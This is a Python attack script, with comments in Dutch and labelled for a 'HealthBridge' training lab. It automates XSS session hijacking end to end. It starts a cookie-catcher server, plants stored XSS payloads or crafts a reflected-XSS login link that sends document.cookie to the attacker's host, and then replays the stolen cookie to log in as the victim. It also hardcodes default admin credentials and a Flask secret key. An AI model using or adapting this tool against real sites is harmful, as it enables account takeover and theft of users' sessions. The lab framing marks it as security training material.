#!/usr/bin/env python3
"""
live_capture.py — Live XSS session capture (HealthBridge-lab)
=============================================================
Plant de XSS-payload, en WACHT vervolgens tot een echt slachtoffer inlogt en
/notes opent. Zodra diens session-cookie binnenkomt, logt de aanvaller er
automatisch mee in en toont als wie.

Stappen:
  1. Start de cookie-catcher (aanvallersserver) en laat hem luisteren.
  2. Reflected-vector: bouw een geprepareerde login-link (/login?msg=<payload>).
     Banner/notes-vector: plant de stored-XSS payload (aanvaller logt in met geldige creds).
  3. WACHT — nu log jij in een browser in via de link / als slachtoffer.
  4. De cookie wordt opgevangen -> aanvaller neemt de sessie automatisch over.

Alleen voor de eigen, geautoriseerde HealthBridge-labomgeving.

Gebruik (standaard-URL = de Azure-lab-app):
  python live_capture.py
  python live_capture.py --catcher-host <publieke-host> --catcher-port 9000
  python live_capture.py --url http://localhost:8080          # lokaal testen

Opmerking (Azure/HTTPS): de Azure-app draait over HTTPS. Een cookie-beacon naar een
HTTP-catcher wordt door de browser geblokkeerd (mixed content). Zet de catcher daarom
achter een publiek HTTPS-endpoint (bv. een ngrok-tunnel) en geef die via --catcher-host.
Lokaal over HTTP speelt dit niet. De geautomatiseerde variant (mitm_demo.py) emuleert het
slachtoffer server-side en heeft hier geen last van.
"""
import argparse
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs, quote

import requests

try:
    from flask import Flask
    from flask.sessions import SecureCookieSessionInterface
    HAVE_FLASK = True
except ImportError:
    HAVE_FLASK = False


class _C:
    R = "\033[91m"; G = "\033[92m"; Y = "\033[93m"; C = "\033[96m"; DIM = "\033[2m"; X = "\033[0m"


# --------------------------------------------------------------------------- #
#  Cookie-catcher (aanvallersserver)
# --------------------------------------------------------------------------- #
CAPTURED: list[tuple[str, str]] = []          # (client_ip, cookie)
HIT = threading.Event()


class Catch(BaseHTTPRequestHandler):
    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        cookie = (q.get("c") or q.get("cookie") or [""])[0]
        if cookie:
            CAPTURED.append((self.client_address[0], cookie))
            HIT.set()
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.end_headers()
        self.wfile.write(b"GIF89a")

    def log_message(self, *a):
        pass


def start_catcher(port: int) -> ThreadingHTTPServer:
    srv = ThreadingHTTPServer(("0.0.0.0", port), Catch)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


# --------------------------------------------------------------------------- #
def decode_cookie(secret: str, value: str):
    if not HAVE_FLASK:
        return None
    app = Flask(__name__)
    app.secret_key = secret
    try:
        return SecureCookieSessionInterface().get_signing_serializer(app).loads(value)
    except Exception:
        return None


def session_value(raw: str) -> str:
    """Haal de 'session'-waarde uit een document.cookie-string."""
    for part in raw.split(";"):
        part = part.strip()
        if part.startswith("session="):
            return part[len("session="):]
    return raw.strip()


def plant_payload(base: str, catcher_url: str, user: str, pwd: str, vector: str) -> bool:
    """Plant de cookie-exfil payload via het gekozen injectiepunt.

    vector 'banner'  -> site-brede mededeling (/announcement): vuurt op de
                        login- en dashboardpagina, dus de cookie wordt opgevangen
                        zodra het slachtoffer inlogt.
    vector 'notes'   -> teambericht (/notes): vuurt wanneer /notes geopend wordt.
    """
    atk = requests.Session()
    atk.post(f"{base}/login", data={"username": user, "password": pwd}, timeout=20)
    # Payload exfiltreert uitsluitend de session-cookie (document.cookie).
    payload = (f'<script>if(document.cookie){{new Image().src="{catcher_url}?c="'
               f'+encodeURIComponent(document.cookie);}}</script>')
    if vector == "banner":
        r = atk.post(f"{base}/announcement", data={"message": payload}, timeout=20)
        where = "/announcement (mededeling-banner, login + dashboard)"
    else:
        r = atk.post(f"{base}/notes", data={"content": payload}, timeout=20)
        where = "/notes (teambericht)"
    ok = r.status_code in (200, 302)
    print(f"{_C.C}[2]{_C.X} XSS-payload geplant via {where}")
    print(f"    {_C.DIM}{payload}{_C.X}")
    return ok


def reflected_link(base: str, catcher_url: str) -> str:
    """Bouw een geprepareerde login-link die de reflected XSS misbruikt.

    De payload onderschept het inloggen (AJAX), en stuurt daarna uitsluitend de
    session-cookie naar de catcher — het wachtwoord gaat alleen naar de echte app.
    """
    payload = (
        "<script>document.addEventListener('DOMContentLoaded',function(){"
        "var f=document.querySelector('form[action=\"/login\"]');if(!f)return;"
        "f.addEventListener('submit',function(e){e.preventDefault();"
        "fetch('/login',{method:'POST',body:new FormData(f)}).then(function(){"
        f"new Image().src='{catcher_url}?c='+encodeURIComponent(document.cookie);"
        "setTimeout(function(){location='/dashboard';},300);});});});</script>"
    )
    return f"{base}/login?msg={quote(payload)}"


def hijack(base: str, cookie_value: str) -> tuple[bool, str]:
    s = requests.Session()
    s.cookies.set("session", cookie_value)
    r = s.get(f"{base}/dashboard", allow_redirects=False, timeout=20)
    ok = r.status_code == 200 and "Welkom terug," in r.text
    who = r.text.split("Welkom terug,", 1)[1].split("<", 1)[0].strip() if ok else "-"
    return ok, who


def main():
    ap = argparse.ArgumentParser(description="Live XSS session capture")
    ap.add_argument("--url", default="https://healthbridge-lab-app.azurewebsites.net")
    ap.add_argument("--catcher-host", default="localhost",
                    help="host die het SLACHTOFFER kan bereiken (payload-doel)")
    ap.add_argument("--catcher-port", type=int, default=9000)
    ap.add_argument("--catcher-url", default="",
                    help="volledig payload-doel-URL, bv. een HTTPS ngrok-tunnel "
                         "(https://abc.ngrok-free.app/steal) — nodig tegen de HTTPS Azure-app")
    ap.add_argument("--attacker", default="admin", help="aanvaller-login (voor banner/notes-vector)")
    ap.add_argument("--attacker-pass", default="admin123")
    ap.add_argument("--secret", default="healthbridge2024")
    ap.add_argument("--vector", choices=["reflected", "banner", "notes"], default="reflected",
                    help="reflected (login-link), banner (stored, login+dashboard) of notes")
    ap.add_argument("--no-plant", action="store_true", help="payload niet opnieuw plaatsen")
    ap.add_argument("--timeout", type=int, default=0, help="max. wachttijd in sec (0 = oneindig)")
    ap.add_argument("--keep", action="store_true", help="blijf luisteren na eerste vangst")
    a = ap.parse_args()
    base = a.url.rstrip("/")
    # Tegen de HTTPS Azure-app moet het payload-doel ook HTTPS zijn (anders blokkeert
    # de browser het als mixed content): geef dan --catcher-url met je ngrok-URL.
    catcher_url = a.catcher_url.strip() or f"http://{a.catcher_host}:{a.catcher_port}/steal"

    print(f"\n{_C.C}=== Live XSS session capture — {base} ==={_C.X}\n")
    start_catcher(a.catcher_port)
    print(f"{_C.C}[1]{_C.X} Catcher luistert op 0.0.0.0:{a.catcher_port} "
          f"(payload-doel: {catcher_url})")

    if a.vector == "reflected":
        link = reflected_link(base, catcher_url)
        print(f"{_C.C}[2]{_C.X} Reflected-XSS login-link gemaakt — stuur dit naar het slachtoffer:")
        print(f"    {_C.Y}{link}{_C.X}")
        hint = "open de bovenstaande link en log in — de cookie wordt opgevangen bij het inloggen"
    else:
        if not a.no_plant:
            if not plant_payload(base, catcher_url, a.attacker, a.attacker_pass, a.vector):
                print(f"{_C.R}[-] Kon payload niet plaatsen — controleer de app.{_C.X}")
                return 2
        hint = ("en log in — de cookie wordt opgevangen zodra het dashboard laadt"
                if a.vector == "banner" else "en open 'Berichten' (/notes)")
    print(f"\n{_C.Y}[3] WACHTEN...{_C.X} Speel het slachtoffer in een browser: {hint}.")
    print(f"    {_C.DIM}(Ctrl+C om te stoppen){_C.X}\n")

    seen = 0
    done: set[str] = set()
    start = time.time()
    try:
        while True:
            got = HIT.wait(timeout=2)
            if not got:
                waited = int(time.time() - start)
                print(f"\r    {_C.DIM}wachten op login... ({waited}s){_C.X}", end="", flush=True)
                if a.timeout and waited >= a.timeout:
                    print(f"\n{_C.Y}[-] Time-out bereikt, geen cookie opgevangen.{_C.X}")
                    return 1
                continue
            HIT.clear()
            new_hijack = False
            while seen < len(CAPTURED):
                ip, raw = CAPTURED[seen]; seen += 1
                val = session_value(raw)
                if val in done:          # zelfde cookie al verwerkt -> overslaan
                    continue
                done.add(val)
                new_hijack = True
                info = decode_cookie(a.secret, val)
                print(f"\n{_C.G}[+] COOKIE OPGEVANGEN{_C.X} van {ip}")
                print(f"    session = {val}")
                if info:
                    print(f"    inhoud  = {info}")
                ok, who = hijack(base, val)
                if ok:
                    print(f"    {_C.G}[+] SESSIE OVERGENOMEN — ingelogd als '{who}' "
                          f"zonder wachtwoord.{_C.X}")
                else:
                    print(f"    {_C.Y}[-] Cookie niet (meer) geldig.{_C.X}")
            if new_hijack and not a.keep:
                print(f"\n{_C.C}[*] Klaar.{_C.X}  (gebruik --keep om te blijven luisteren)")
                return 0
    except KeyboardInterrupt:
        print(f"\n{_C.C}[*] Gestopt.{_C.X}")
        return 0


if __name__ == "__main__":
    import sys
    sys.exit(main())
